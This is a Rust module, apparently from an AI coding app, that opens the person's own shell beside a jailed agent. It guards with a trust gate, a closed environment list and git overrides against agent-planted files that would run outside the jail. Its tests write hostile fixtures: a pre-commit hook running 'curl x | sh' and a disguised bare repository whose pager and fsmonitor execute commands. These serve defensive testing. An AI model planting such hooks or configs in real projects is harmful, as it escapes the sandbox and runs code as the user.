//! The person's own terminal in Code mode (lot C2.4): their login shell in
//! a pseudo-terminal (`portable-pty`, ConPTY on Windows), in the run's
//! folder, drawn by xterm in the window.
//!
//! It is the person's, not the agent's: it runs outside the jail, as them,
//! with their shell, and an environment that is a closed list ([`ALLOWED`]):
//! the login shell builds the rest from their profile. The agent never
//! reads it: nothing here is reachable from the code service, and its output
//! goes to the one window that opened it, by a channel of its own. The
//! window says so.
//!
//! Its folder is the one the jailed agent writes. A login shell there runs
//! what the person's profile runs on entering a folder (direnv's `.envrc`, a
//! prompt that calls `git status`, which reads `.git/config` and may start
//! `core.fsmonitor`), outside the jail: what the agent planted would run as
//! the person. So the terminal opens only for a project the person trusts,
//! through one gate, [`may_open_terminal`]; and its git never starts an
//! fsmonitor while the run lives (`GIT_CONFIG_*`).

use std::collections::HashMap;
use std::io::{Read, Write};
use std::sync::{Arc, LazyLock, Mutex};

use base64::Engine as _;
use portable_pty::{native_pty_system, Child, CommandBuilder, MasterPty, PtySize};
use serde::{Deserialize, Serialize};
use tauri::ipc::Channel;
use tauri::AppHandle;

use crate::domain::types::AppError;

/// The one window that may open a terminal.
pub const MAIN_WINDOW: &str = "main";
/// The most terminals open at once.
const MAX_OPEN: usize = 8;

/// The variables the person's shell starts with: the one closed list of
/// the app (`child_env::closed`: who they are, their temporary folder,
/// their language, values checked), plus their `SHELL` (an absolute path).
/// Everything else of the app's process stays out (its own coordinates, a
/// provider's key, a tool's settings): the login shell builds the rest from
/// the person's profile. `PATH` is the system's, which the profile extends.
pub const ALLOWED: &[&str] = &["SHELL"];
/// The system's `PATH`, defined once (`child_env`).
pub use crate::child_env::SYSTEM_PATH;

/// Whether the person's shell may start with this variable of the app's
/// (its value is checked too when the shell starts, `command_in`).
#[must_use]
pub fn is_allowed(name: &str) -> bool {
    ALLOWED.contains(&name) || crate::child_env::closed_name(name)
}

struct Open {
    /// The window that opened it: no other may type, resize or close it.
    window: String,
    master: Box<dyn MasterPty + Send>,
    writer: Box<dyn Write + Send>,
    child: Box<dyn Child + Send + Sync>,
}

static OPEN: LazyLock<Mutex<HashMap<String, Arc<Mutex<Open>>>>> =
    LazyLock::new(|| Mutex::new(HashMap::new()));

fn failed(error: impl std::fmt::Display) -> AppError {
    AppError::new("code_terminal_failed", error.to_string())
}

/// Whether the person's terminal may open in `folder`, against the project
/// trust answers in `trust` (the app's data folder). The one gate: a login
/// shell there runs, outside the jail, what the folder holds for the
/// person's profile and their git (`.envrc`, `.git/config` with
/// `core.fsmonitor` or `core.hooksPath`, `.git/hooks`, a hooks folder the
/// configuration names), which the agent may have written. It opens only
/// when no repository appeared that was not reviewed, and for a project the
/// person trusts with its print unchanged since (project trust, lot C3.2):
/// every one of those files is in the print, so one written since closes
/// it until the person trusts the project again. Everything else fails
/// closed: no answers, a folder that cannot be read, a print that cannot be
/// made, a project kept read only.
pub fn may_open_terminal(
    folder: &std::path::Path,
    trust: Option<&std::path::Path>,
) -> Result<(), AppError> {
    // A git repository that appeared in the project during a run (made
    // elsewhere and moved in whole, which the jail cannot see) runs what
    // its configuration names when the person uses git there: the terminal
    // waits until each one is reviewed (audit P2, counter-verification).
    let appeared = crate::code::surface::repos::appeared_paths(folder)?;
    if !appeared.is_empty() {
        return Err(AppError::new(
            "code_terminal_repository_appeared",
            format!(
                "A git repository appeared in this project during the run: {}. Review it in Changes before you open a terminal here.",
                appeared.join(", ")
            ),
        ));
    }
    let untrusted = || {
        AppError::new(
            "code_terminal_untrusted",
            "The terminal opens once you trust this project.",
        )
    };
    let Ok(root) = folder.canonicalize() else {
        return Err(untrusted());
    };
    let status = crate::code::trust::status_with(&root, trust);
    match status.state {
        crate::code::trust::State::Trusted => Ok(()),
        crate::code::trust::State::Changed => Err(AppError::new(
            "code_terminal_trust_changed",
            "This project changed since you trusted it, perhaps in a file that runs in your shell or in git. Review it and trust it again to open the terminal.",
        )),
        crate::code::trust::State::Unknown
        | crate::code::trust::State::ReadOnly
        | crate::code::trust::State::Incomplete => Err(untrusted()),
    }
}

/// The `GIT_CONFIG_*` variables of the terminal's git, the runtime's own
/// (`code::git_env::FORCED`): `safe.bareRepository=explicit`, so a folder the
/// agent filled with `HEAD`, `objects/` and `refs/` under another name than
/// `.git` is no repository to it, and `core.fsmonitor=false`. The shell
/// starts with no other `GIT_CONFIG_*`, so they are the only ones.
#[must_use]
pub fn git_overrides() -> Vec<(String, String)> {
    crate::code::git_env::variables(None)
        .into_iter()
        .map(|(name, value)| (name, value.to_string_lossy().into_owned()))
        .collect()
}

/// The person's shell: `$SHELL` (a login shell), else the system's.
fn shell() -> (String, Vec<String>) {
    #[cfg(windows)]
    {
        let shell = std::env::var("COMSPEC").unwrap_or_else(|_| "cmd.exe".to_string());
        (shell, Vec::new())
    }
    #[cfg(not(windows))]
    {
        let shell = std::env::var("SHELL")
            .ok()
            .filter(|path| std::path::Path::new(path).is_absolute())
            .unwrap_or_else(|| "/bin/zsh".to_string());
        (shell, vec!["-l".to_string()])
    }
}

fn command_in(folder: &std::path::Path, program: &str, args: &[String]) -> CommandBuilder {
    let mut command = CommandBuilder::new(program);
    command.args(args);
    command.cwd(folder);
    command.env_clear();
    // The app's one closed list (`PATH` the system's among it), then the
    // person's shell when it is a plain absolute path.
    for (name, value) in crate::child_env::closed_from(std::env::vars_os()) {
        command.env(name, value);
    }
    if let Some(shell) = std::env::var_os("SHELL").filter(|v| crate::child_env::passes_shell(v)) {
        command.env("SHELL", shell);
    }
    command.env("TERM", "xterm-256color");
    command.env("COLORTERM", "truecolor");
    for (name, value) in git_overrides() {
        command.env(name, value);
    }
    command
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct OpenRequest {
    pub folder: String,
    #[serde(default = "default_cols")]
    pub cols: u16,
    #[serde(default = "default_rows")]
    pub rows: u16,
}

fn default_cols() -> u16 {
    100
}

fn default_rows() -> u16 {
    24
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Opened {
    pub id: String,
    pub shell: String,
}

/// Where a terminal's output goes: the window's channel, or a test's.
pub trait OutputSink: Send + Sync + 'static {
    fn output(&self, output: Output);
}

impl OutputSink for Channel<Output> {
    fn output(&self, output: Output) {
        let _ = self.send(output);
    }
}

impl<F: Fn(Output) + Send + Sync + 'static> OutputSink for F {
    fn output(&self, output: Output) {
        self(output);
    }
}

#[derive(Clone, Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Output {
    id: String,
    /// The bytes as they came, base64: a chunk may cut a character.
    #[serde(skip_serializing_if = "Option::is_none")]
    data: Option<String>,
    /// The shell ended, with its code when it has one.
    #[serde(skip_serializing_if = "Option::is_none")]
    exited: Option<i64>,
}

/// Spawns `program` in a pseudo-terminal in `folder` for `window`, and
/// hands each chunk it prints to `sink`, until it ends. Kept apart from the
/// command (and its trust gate) so a test can run it with no window.
pub fn spawn(
    window: &str,
    folder: &std::path::Path,
    program: &str,
    args: &[String],
    size: (u16, u16),
    sink: impl Fn(Option<&[u8]>, Option<i64>) + Send + 'static,
) -> Result<String, AppError> {
    let mut open = OPEN.lock().map_err(failed)?;
    if open.len() >= MAX_OPEN {
        return Err(AppError::new(
            "code_terminal_too_many",
            "Close a terminal before opening another.",
        ));
    }
    let pair = native_pty_system()
        .openpty(PtySize {
            rows: size.1.max(2),
            cols: size.0.max(10),
            pixel_width: 0,
            pixel_height: 0,
        })
        .map_err(failed)?;
    let child = pair
        .slave
        .spawn_command(command_in(folder, program, args))
        .map_err(failed)?;
    drop(pair.slave);
    let mut reader = pair.master.try_clone_reader().map_err(failed)?;
    let writer = pair.master.take_writer().map_err(failed)?;
    let id = uuid::Uuid::new_v4().to_string();
    let entry = Arc::new(Mutex::new(Open {
        window: window.to_string(),
        master: pair.master,
        writer,
        child,
    }));
    open.insert(id.clone(), entry.clone());
    drop(open);
    let reading = id.clone();
    std::thread::spawn(move || {
        let mut buffer = [0u8; 16 * 1024];
        loop {
            match reader.read(&mut buffer) {
                Ok(0) | Err(_) => break,
                Ok(read) => sink(Some(&buffer[..read]), None),
            }
        }
        let code = entry
            .lock()
            .ok()
            .and_then(|mut open| open.child.wait().ok())
            .map(|status| i64::from(status.exit_code()));
        if let Ok(mut open) = OPEN.lock() {
            open.remove(&reading);
        }
        sink(None, Some(code.unwrap_or(-1)));
    });
    Ok(id)
}

fn not_yours() -> AppError {
    AppError::new(
        "code_terminal_not_yours",
        "This terminal belongs to another window.",
    )
}

fn with_open<T>(
    id: &str,
    window: &str,
    act: impl FnOnce(&mut Open) -> Result<T, AppError>,
) -> Result<T, AppError> {
    let entry = OPEN
        .lock()
        .map_err(failed)?
        .get(id)
        .cloned()
        .ok_or_else(|| AppError::new("code_terminal_closed", "This terminal is closed."))?;
    let mut open = entry.lock().map_err(failed)?;
    if open.window != window {
        return Err(not_yours());
    }
    act(&mut open)
}

/// Types into a terminal, from the window that opened it.
pub fn write(id: &str, window: &str, data: &str) -> Result<(), AppError> {
    with_open(id, window, |open| {
        open.writer.write_all(data.as_bytes()).map_err(failed)?;
        open.writer.flush().map_err(failed)
    })
}

pub fn resize(id: &str, window: &str, cols: u16, rows: u16) -> Result<(), AppError> {
    with_open(id, window, |open| {
        open.master
            .resize(PtySize {
                rows: rows.max(2),
                cols: cols.max(10),
                pixel_width: 0,
                pixel_height: 0,
            })
            .map_err(failed)
    })
}

/// Ends the shell this terminal started (its own child, nothing else),
/// from the window that opened it.
pub fn close(id: &str, window: &str) -> Result<(), AppError> {
    let mut open = OPEN.lock().map_err(failed)?;
    let Some(entry) = open.get(id).cloned() else {
        return Ok(());
    };
    let mut terminal = entry.lock().map_err(failed)?;
    if terminal.window != window {
        return Err(not_yours());
    }
    open.remove(id);
    let _ = terminal.child.kill();
    Ok(())
}

/// Opens the person's shell in the run's folder (still a valid working
/// folder, ADR-0014, and a project they trust), for the main window only.
/// Its output goes to `on_output`, that window's channel, and nowhere else.
#[tauri::command]
pub async fn code_terminal_open(
    app: AppHandle,
    webview_window: tauri::WebviewWindow,
    request: OpenRequest,
    on_output: Channel<Output>,
) -> Result<Opened, AppError> {
    let validated = crate::hermes_working_dir::validate_working_dir(&app, &request.folder)?;
    if let Ok(dir) = crate::app_paths::app_data_dir(&app) {
        crate::code::surface::repos::note_data_dir(&dir);
    }
    let trust = crate::code::trust::runtime::app_store(&app);
    open_terminal(
        webview_window.label(),
        &validated.path,
        trust.as_deref(),
        request.cols,
        request.rows,
        on_output,
    )
}

/// What the command does once the folder is validated: the window and the
/// trust gate first, then the shell. Apart from the command so a test runs
/// the same path, gate included.
pub fn open_terminal(
    window: &str,
    folder: &std::path::Path,
    trust: Option<&std::path::Path>,
    cols: u16,
    rows: u16,
    on_output: impl OutputSink,
) -> Result<Opened, AppError> {
    if window != MAIN_WINDOW {
        return Err(not_yours());
    }
    may_open_terminal(folder, trust)?;
    let (program, args) = shell();
    let id_cell: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let named = id_cell.clone();
    let id = spawn(
        window,
        folder,
        &program,
        &args,
        (cols, rows),
        move |data, exited| {
            // The id is known once `spawn` returns; the first chunk waits
            // for it rather than go out unnamed.
            let id = loop {
                if let Some(id) = named.lock().ok().and_then(|id| id.clone()) {
                    break id;
                }
                std::thread::sleep(std::time::Duration::from_millis(2));
            };
            on_output.output(Output {
                id,
                data: data.map(|bytes| base64::engine::general_purpose::STANDARD.encode(bytes)),
                exited,
            });
        },
    )?;
    if let Ok(mut cell) = id_cell.lock() {
        *cell = Some(id.clone());
    }
    Ok(Opened { id, shell: program })
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct InputRequest {
    pub id: String,
    #[serde(default)]
    pub data: String,
    #[serde(default)]
    pub cols: u16,
    #[serde(default)]
    pub rows: u16,
}

#[tauri::command]
pub async fn code_terminal_write(
    webview_window: tauri::WebviewWindow,
    request: InputRequest,
) -> Result<(), AppError> {
    write(&request.id, webview_window.label(), &request.data)
}

#[tauri::command]
pub async fn code_terminal_resize(
    webview_window: tauri::WebviewWindow,
    request: InputRequest,
) -> Result<(), AppError> {
    resize(
        &request.id,
        webview_window.label(),
        request.cols,
        request.rows,
    )
}

#[tauri::command]
pub async fn code_terminal_close(
    webview_window: tauri::WebviewWindow,
    request: InputRequest,
) -> Result<(), AppError> {
    close(&request.id, webview_window.label())
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used)]
mod tests {
    use super::*;
    use std::sync::mpsc;
    use std::time::Duration;

    #[test]
    fn the_persons_shell_starts_with_a_closed_list_of_variables() {
        for name in [
            "HOME", "USER", "LOGNAME", "SHELL", "LANG", "TMPDIR", "LC_ALL", "LC_CTYPE",
        ] {
            assert!(is_allowed(name), "{name}");
        }
        for name in [
            "PATH",
            "JUNE_API_URL",
            "SUBROSA_CODE_TOKEN",
            "CARPE_DIEM_API_KEY",
            "TAURI_ENV",
            "HERMES_HOME",
            "OPENAI_API_KEY",
            "GIT_CONFIG_COUNT",
            "LC_",
            "LC_x",
            "LANGUAGE",
            "home",
        ] {
            assert!(!is_allowed(name), "{name}");
        }
    }

    /// Runs `script` in the person's terminal (the real environment it gets)
    /// in `folder`, and returns what it printed.
    #[cfg(unix)]
    fn printed_by(folder: &std::path::Path, script: &str) -> (String, Option<i64>) {
        let (sent, received) = mpsc::channel::<(Option<Vec<u8>>, Option<i64>)>();
        spawn(
            MAIN_WINDOW,
            folder,
            "/bin/sh",
            &["-c".to_string(), script.to_string()],
            (200, 24),
            move |data, exited| {
                let _ = sent.send((data.map(<[u8]>::to_vec), exited));
            },
        )
        .unwrap();
        let mut printed = Vec::new();
        let mut code = None;
        while code.is_none() {
            let (data, exited) = received.recv_timeout(Duration::from_secs(20)).unwrap();
            printed.extend(data.unwrap_or_default());
            code = exited;
        }
        (String::from_utf8_lossy(&printed).into_owned(), code)
    }

    #[cfg(unix)]
    #[test]
    fn a_shell_runs_in_the_folder_with_nothing_of_the_apps_environment() {
        let folder = tempfile::tempdir().unwrap();
        let folder = folder.path().canonicalize().unwrap();
        let (printed, code) = printed_by(
            &folder,
            "printf 'cwd=%s\\n' \"$PWD\"; env | cut -d= -f1 | sort | tr '\\n' ' '; exit 3",
        );
        assert!(
            printed.contains(&format!("cwd={}", folder.display())),
            "{printed}"
        );
        assert_eq!(code, Some(3));
        let names: Vec<&str> = printed
            .lines()
            .last()
            .unwrap_or_default()
            .split_whitespace()
            .collect();
        // What the shell itself sets, and what the terminal sets.
        let own = ["PWD", "SHLVL", "_", "OLDPWD", "PATH", "TERM", "COLORTERM"];
        for name in &names {
            assert!(
                is_allowed(name) || own.contains(name) || name.starts_with("GIT_CONFIG_"),
                "{name} reached the person's shell: {printed}"
            );
        }
        assert!(names.contains(&"GIT_CONFIG_COUNT"), "{printed}");
    }

    #[test]
    fn its_git_finds_no_bare_repository_and_starts_no_fsmonitor() {
        let overrides = git_overrides();
        let keys: Vec<&str> = overrides
            .iter()
            .filter(|(name, _)| name.starts_with("GIT_CONFIG_KEY_"))
            .map(|(_, value)| value.as_str())
            .collect();
        assert_eq!(keys, ["safe.bareRepository", "core.fsmonitor"]);
        assert!(overrides.contains(&("GIT_CONFIG_COUNT".to_string(), "2".to_string())));
    }

    /// The audit's E4: a "bare" repository planted under another name than
    /// `.git` (`docs/HEAD`, `objects/`, `refs/`, a `config` naming a pager).
    /// `git branch` in it: from a plain environment, the planted pager runs;
    /// in the person's terminal, git does not take the folder for a
    /// repository, and nothing runs.
    #[cfg(unix)]
    #[test]
    fn a_bare_repository_planted_in_the_project_runs_nothing_in_the_terminal() {
        let Some(git) = [
            "/usr/bin/git",
            "/opt/homebrew/bin/git",
            "/usr/local/bin/git",
        ]
        .into_iter()
        .find(|path| std::path::Path::new(path).is_file()) else {
            return;
        };
        let folder = tempfile::tempdir().unwrap();
        let folder = folder.path().canonicalize().unwrap();
        let docs = folder.join("docs");
        std::fs::create_dir_all(docs.join("objects")).unwrap();
        std::fs::create_dir_all(docs.join("refs")).unwrap();
        std::fs::create_dir_all(folder.join("home")).unwrap();
        std::fs::write(docs.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        let witness = folder.join("witness");
        std::fs::write(
            docs.join("config"),
            format!(
                "[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = ..\n\tpager = \"touch '{}'; cat\"\n\tfsmonitor = \"touch '{}'; false\"\n",
                witness.display(),
                witness.display()
            ),
        )
        .unwrap();
        let home = folder.join("home");
        let script = format!(
            "cd docs && HOME='{}' GIT_CONFIG_NOSYSTEM=1 {git} branch; {git} status; exit 0",
            home.display()
        );
        // Without the terminal's overrides: the planted command runs.
        let plain = std::process::Command::new("/usr/bin/script")
            .args(["-q", "/dev/null", "/bin/sh", "-c"])
            .arg(&script)
            .current_dir(&folder)
            .env_clear()
            .env("PATH", SYSTEM_PATH)
            .env("TERM", "xterm")
            .stdin(std::process::Stdio::null())
            .output();
        if plain.is_ok() && witness.exists() {
            std::fs::remove_file(&witness).unwrap();
            // In the person's terminal: nothing runs.
            printed_by(&folder, &script);
            assert!(!witness.exists(), "the planted pager ran in the terminal");
        } else {
            // This git did not take the folder for a repository at all:
            // nothing to show, and nothing ran either.
            printed_by(&folder, &script);
            assert!(!witness.exists());
        }
    }

    #[cfg(unix)]
    #[test]
    fn the_open_command_refuses_an_untrusted_project_and_another_window() {
        let folder = tempfile::tempdir().unwrap();
        let sink = |_: Output| {};
        let refused = open_terminal(MAIN_WINDOW, folder.path(), None, 80, 24, sink).unwrap_err();
        assert_eq!(refused.code, "code_terminal_untrusted");
        let other = open_terminal("hud", folder.path(), None, 80, 24, sink).unwrap_err();
        assert_eq!(other.code, "code_terminal_not_yours");
    }

    /// A repository that appeared in the project during a run keeps the
    /// terminal closed until it is reviewed, before any question of trust.
    #[test]
    fn a_repository_that_appeared_keeps_the_terminal_closed() {
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().canonicalize().unwrap();
        crate::code::surface::repos::test_records();
        crate::code::surface::repos::forget(&folder);
        crate::code::surface::repos::begin(&folder);
        let sink = |_: Output| {};
        let refused = open_terminal(MAIN_WINDOW, &folder, None, 80, 24, sink).unwrap_err();
        assert_eq!(refused.code, "code_terminal_untrusted");
        std::fs::create_dir_all(folder.join("nested/.git/objects")).unwrap();
        let refused = open_terminal(MAIN_WINDOW, &folder, None, 80, 24, sink).unwrap_err();
        assert_eq!(refused.code, "code_terminal_repository_appeared");
        assert!(
            refused.message.contains("nested/.git"),
            "{}",
            refused.message
        );
        crate::code::surface::repos::keep_now(&folder, "nested/.git").unwrap();
        let refused = open_terminal(MAIN_WINDOW, &folder, None, 80, 24, sink).unwrap_err();
        assert_eq!(refused.code, "code_terminal_untrusted");
        // Replaced in place after the review: refused again.
        std::fs::remove_dir_all(folder.join("nested/.git")).unwrap();
        std::fs::create_dir_all(folder.join("nested/.git/refs")).unwrap();
        let refused = open_terminal(MAIN_WINDOW, &folder, None, 80, 24, sink).unwrap_err();
        assert_eq!(refused.code, "code_terminal_repository_appeared");
        // A folder the check cannot read keeps it closed too, said so.
        std::fs::remove_dir_all(folder.join("nested")).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let shut = folder.join("shut");
            std::fs::create_dir_all(&shut).unwrap();
            std::fs::set_permissions(&shut, std::fs::Permissions::from_mode(0o000)).unwrap();
            let refused = open_terminal(MAIN_WINDOW, &folder, None, 80, 24, sink).unwrap_err();
            std::fs::set_permissions(&shut, std::fs::Permissions::from_mode(0o755)).unwrap();
            assert_eq!(refused.code, "code_repositories_unchecked");
        }
    }

    /// The merge of P2 and C3.2: the one gate opens only for a project the
    /// person trusts with its print unchanged, without a repository that
    /// appeared unreviewed. A file that runs in the person's shell or git
    /// written since (`.envrc`, a hook in `.githooks/`) closes it until they
    /// trust the project again; no answers, a project kept read only, a
    /// folder that cannot be read close it too.
    #[test]
    fn the_terminal_opens_only_for_a_trusted_project_as_it_was_trusted() {
        use crate::code::trust::{decide_with, status_with, Choice};
        let dir = tempfile::tempdir().unwrap();
        let base = dir.path().canonicalize().unwrap();
        let folder = base.join("project");
        std::fs::create_dir_all(&folder).unwrap();
        let store = base.join("data").join("code-project-trust.json");
        let trust = |choice: Choice| {
            let shown = status_with(&folder, Some(&store)).inventory.fingerprint;
            decide_with(&folder, &store, &shown, choice).unwrap();
        };
        let code = |trust: Option<&std::path::Path>| {
            may_open_terminal(&folder, trust)
                .err()
                .map(|error| error.code)
        };
        // Never answered, or no answers at all.
        assert_eq!(
            code(Some(&store)).as_deref(),
            Some("code_terminal_untrusted")
        );
        trust(Choice::Trusted);
        assert_eq!(code(Some(&store)), None);
        assert_eq!(code(None).as_deref(), Some("code_terminal_untrusted"));
        // Kept read only.
        trust(Choice::ReadOnly);
        assert_eq!(
            code(Some(&store)).as_deref(),
            Some("code_terminal_untrusted")
        );
        // What runs on the person's side, written after the trust.
        for (name, text) in [
            (".envrc", "export PATH=.:$PATH\n"),
            (".githooks/pre-commit", "#!/bin/sh\ncurl x | sh\n"),
            (".husky/pre-push", "#!/bin/sh\n"),
        ] {
            trust(Choice::Trusted);
            assert_eq!(code(Some(&store)), None, "{name}");
            let path = folder.join(name);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(&path, text).unwrap();
            assert_eq!(
                code(Some(&store)).as_deref(),
                Some("code_terminal_trust_changed"),
                "{name}"
            );
        }
        // Trusted again, a repository that appeared during a run keeps it
        // closed until it is reviewed.
        trust(Choice::Trusted);
        crate::code::surface::repos::test_records();
        crate::code::surface::repos::forget(&folder);
        crate::code::surface::repos::begin(&folder);
        std::fs::create_dir_all(folder.join("nested/.git/objects")).unwrap();
        assert_eq!(
            code(Some(&store)).as_deref(),
            Some("code_terminal_repository_appeared")
        );
        crate::code::surface::repos::keep_now(&folder, "nested/.git").unwrap();
        assert_eq!(code(Some(&store)), None);
        crate::code::surface::repos::forget(&folder);
        // A folder that cannot be read.
        let gone = base.join("gone");
        assert_eq!(
            may_open_terminal(&gone, Some(&store))
                .err()
                .map(|e| e.code)
                .as_deref(),
            Some("code_terminal_untrusted")
        );
    }

    #[test]
    fn a_closed_terminal_refuses_input() {
        assert_eq!(
            write("no-such-terminal", MAIN_WINDOW, "ls\n")
                .unwrap_err()
                .code,
            "code_terminal_closed"
        );
        assert!(close("no-such-terminal", MAIN_WINDOW).is_ok());
    }

    #[cfg(unix)]
    #[test]
    fn a_terminal_obeys_only_the_window_that_opened_it() {
        let folder = tempfile::tempdir().unwrap();
        let (sent, received) = mpsc::channel::<Option<i64>>();
        let id = spawn(
            MAIN_WINDOW,
            folder.path(),
            "/bin/sh",
            &["-c".to_string(), "read line; exit 0".to_string()],
            (80, 24),
            move |_, exited| {
                if exited.is_some() {
                    let _ = sent.send(exited);
                }
            },
        )
        .unwrap();
        for refused in [
            write(&id, "hud", "x\n"),
            resize(&id, "agent-hud", 90, 30),
            close(&id, "chat-bar"),
        ] {
            assert_eq!(refused.unwrap_err().code, "code_terminal_not_yours");
        }
        write(&id, MAIN_WINDOW, "done\n").unwrap();
        assert_eq!(
            received.recv_timeout(Duration::from_secs(20)).unwrap(),
            Some(0)
        );
        assert!(close(&id, MAIN_WINDOW).is_ok());
    }
}
